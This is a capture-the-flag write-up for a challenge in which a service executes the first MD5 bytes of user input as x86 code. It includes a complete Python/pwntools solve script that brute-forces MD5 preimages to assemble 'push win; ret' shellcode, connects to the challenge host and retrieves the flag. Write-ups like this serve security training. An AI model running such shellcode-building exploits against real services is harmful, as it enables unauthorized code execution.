## Challenge Description
> The easy path is gone. Build your own path to victory.

> 52.59.124.14:5011 
---

### TL;DR

Service stores MD5(input)[0:4] in a buffer and executes it as x86 code. Exploit: brute-force MD5 prefixes to build `push <win_addr>; ret` shellcode.

### Vulnerability

1. Service reads lines and stores first 4 bytes of MD5 hash at user-controlled offsets
2. When buffer is "full", it executes the buffer as native code
3. Service leaks the address of `win()` function

### Exploitation

### Step 1: Hash Identification
Test string `aN9` has MD5 = `ebfe416b...` where `eb fe` = `jmp -2` (infinite loop). Confirmed the service uses MD5 and stores the first 4 bytes.

### Step 2: Build Shellcode
Target: `push <win_addr>; ret` → bytes: `68 XX XX XX XX c3`

Split across two words:
- **Word 0**: `68` + `win[0:3]` (4 bytes)
- **Word 1**: `win[3]` + `c3` + padding (4 bytes)

### Step 3: Brute-force MD5 Preimages
Created multi-threaded C bruteforcer to find strings where:
- `md5(line0)` starts with `68 win[0:3]` (32-bit match)
- `md5(line1)` starts with `win[3] c3` (16-bit match)

Search space: `HC4_<16 hex digits>` → finds matches in seconds

### Step 4: Send Payload
```
1. Parse leaked win() address
2. Brute-force two preimage strings
3. Send line0 at offset 0
4. Send line1 at offset 4
5. Send overflow trigger
6. Receive flag
```

### Script

**solve.py**: Pure Python exploit with built-in parallel MD5 bruteforcer

```python
#!/usr/bin/env python3
from __future__ import annotations

import hashlib
import os
import re
import struct
import sys
from concurrent.futures import ProcessPoolExecutor, as_completed
from typing import Optional

from pwn import context, log, remote


HOST = os.environ.get("HOST", "52.59.124.14")
PORT = int(os.environ.get("PORT", "5011"))


def p32(x: int) -> bytes:
    return struct.pack("<I", x & 0xFFFFFFFF)


def _brute_range(start: int, end: int, target_prefix: bytes, prefix_bytes: bytes) -> Optional[bytes]:
    """Brute-force a range of values."""
    target_len = len(target_prefix)
    
    for i in range(start, end):
        hex_str = f"{i:016x}".encode()
        candidate = prefix_bytes + hex_str
        digest = hashlib.md5(candidate).digest()
        
        if digest[:target_len] == target_prefix:
            return candidate
    
    return None


def brute_prefix(target_prefix: bytes, prefix: str = "HC4_", num_workers: Optional[int] = None) -> bytes:
    """Brute-force MD5 prefix collision using parallel processing."""
    if num_workers is None:
        num_workers = os.cpu_count() or 4
    
    log.info(f"Brute-forcing {len(target_prefix)}-byte MD5 prefix: {target_prefix.hex()}")
    
    prefix_bytes = prefix.encode()
    chunk_size = 5000000  # 5M per chunk
    max_search = 0x100000000 if len(target_prefix) == 4 else 0x100000
    
    with ProcessPoolExecutor(max_workers=num_workers) as executor:
        futures = {}
        for i in range(0, max_search, chunk_size):
            end = min(i + chunk_size, max_search)
            future = executor.submit(_brute_range, i, end, target_prefix, prefix_bytes)
            futures[future] = (i, end)
        
        for future in as_completed(futures):
            result = future.result()
            if result is not None:
                executor.shutdown(wait=False, cancel_futures=True)
                log.success(f"Found: {result.decode()}")
                return result
    
    raise RuntimeError(f"No MD5 collision found for {target_prefix.hex()}")


def exploit() -> str:
    context.log_level = os.environ.get("LOG", "info")
    
    log.info(f"Connecting to {HOST}:{PORT}")
    io = remote(HOST, PORT)
    banner = io.recvuntil(b"> ", timeout=3)
    m = re.search(rb"win\(\) is at (0x[0-9a-fA-F]+)", banner)
    if not m:
        raise RuntimeError(f"failed to parse win() from banner: {banner!r}")
    win = int(m.group(1), 16)
    log.success(f"Leaked win() address: {hex(win)}")

    win_le = p32(win)
    target0 = b"\x68" + win_le[:3]  # push imm32
    target1_prefix = win_le[3:4] + b"\xC3"  # last byte + ret

    log.info("Brute-forcing 4-byte MD5 prefix...")
    line0 = brute_prefix(target0)
    
    log.info("Brute-forcing 2-byte MD5 prefix...")
    line1 = brute_prefix(target1_prefix)

    log.info("Sending payload...")
    io.sendline(line0)
    io.recvuntil(b"Offset for next hash", timeout=3)
    io.sendline(b"4")
    io.recvuntil(b"> ", timeout=3)

    io.sendline(line1)
    io.recvuntil(b"Offset for next hash", timeout=3)
    io.sendline(b"100000")
    io.recvuntil(b"> ", timeout=3)

    io.sendline(b"TRIGGER")
    out = io.recvall(timeout=2) or b""
    io.close()

    mflag = re.search(rb"ENO\{[^}]+\}", out)
    if not mflag:
        raise RuntimeError(f"flag not found; got {out!r}")
    flag = mflag.group(0).decode()
    log.success(f"Flag: {flag}")
    return flag


def main() -> int:
    try:
        flag = exploit()
    except Exception as e:
        print(f"error: {e}", file=sys.stderr)
        return 1
    print(flag)
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
```

>`ENO{n0_sl3d_n0_pr0bl3m_d1r3ct_h1t}`
